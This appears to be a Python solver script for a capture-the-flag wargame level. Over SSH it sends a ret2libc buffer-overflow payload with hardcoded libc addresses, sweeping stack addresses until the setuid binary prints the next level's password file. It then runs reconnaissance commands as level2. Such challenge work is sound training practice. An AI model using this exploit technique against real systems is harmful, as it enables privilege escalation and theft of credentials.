#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko
from pwn import p32

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
NONCE = os.environ.get("VERIFY_NONCE", "manual")


def shell_quote(s):
    return "'" + s.replace("'", "'\\''") + "'"


def connect(user, password):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(
        HOST,
        port=PORT,
        username=user,
        password=password,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    return c


def run(c, cmd, timeout=12):
    stdin, stdout, stderr = c.exec_command(cmd, timeout=timeout)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    return out, err, stdout.channel.recv_exit_status()


def recover_level2_password():
    c = connect("level1", "level1")
    offset = 1036
    system = 0xB7E24040
    exit_addr = 0xB7E16990
    cmd = b"cat /home/level2/.pass #"
    remote_py = (
        "import sys,subprocess,binascii,time;"
        "p=binascii.unhexlify(sys.argv[1]);"
        "q=subprocess.Popen(['/levels/level1',p],stdout=subprocess.PIPE,stderr=subprocess.PIPE);"
        "t=time.time();\n"
        "while q.poll() is None and time.time()-t<0.5: time.sleep(0.01)\n"
        "if q.poll() is None: q.kill()\n"
        "o,e=q.communicate();sys.stdout.write(o);sys.stderr.write(e)"
    )

    def payload(arg):
        b = cmd + b"A" * (offset - len(cmd)) + p32(system) + p32(exit_addr) + p32(arg)
        if b"\x00" in b or b"\x0a" in b:
            return None
        return b.hex()

    # Direct gdb placed the argv buffer at 0xbffff490; Python Popen shifts it,
    # so sweep the top stack region. This is a local challenge binary execution
    # on the remote challenge host, reached only through the challenge SSH.
    for i, arg in enumerate(range(0xBFFDE000, 0xC0000000, 0x10)):
        hx = payload(arg)
        if hx is None:
            continue
        out, err, _ = run(c, "/usr/bin/python2 -c %s %s" % (shell_quote(remote_py), hx), timeout=4)
        text = (out + "\n" + err).strip()
        m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\"<>\\\[\]-]+", text)
        if m:
            print("LEVEL1_NONCE:%s" % NONCE)
            print("LEVEL2_PASSWORD:%s" % m.group(0))
            c.close()
            return m.group(0)
        if i % 256 == 0:
            print("level1-sweep tried=%d arg=%#x" % (i, arg), flush=True)
    c.close()
    raise RuntimeError("could not recover level2 password from level1")


def recon_level2(password):
    c = connect("level2", password)
    commands = [
        'printf "LEVEL2_NONCE:%s\\n"' % NONCE,
        "id",
        "pwd",
        "cat /home/level2/readme 2>/dev/null || true",
        "printf 'level2_pass='; cat /home/level2/.pass; echo",
        "ls -la /home/level2 /levels",
        "file /levels/level2 2>/dev/null || true",
        "strings -a /levels/level2 | sed -n '1,120p'",
    ]
    for cmd in commands:
        out, err, rc = run(c, cmd, timeout=15)
        print("### CMD:", cmd)
        print(out, end="" if out.endswith("\n") else "\n")
        if err:
            print("### STDERR:", err, end="" if err.endswith("\n") else "\n")
        print("### RC:", rc)
    c.close()


def main():
    pw = os.environ.get("LEVEL2_PASSWORD")
    if not pw:
        pw = recover_level2_password()
    recon_level2(pw)


if __name__ == "__main__":
    sys.exit(main())
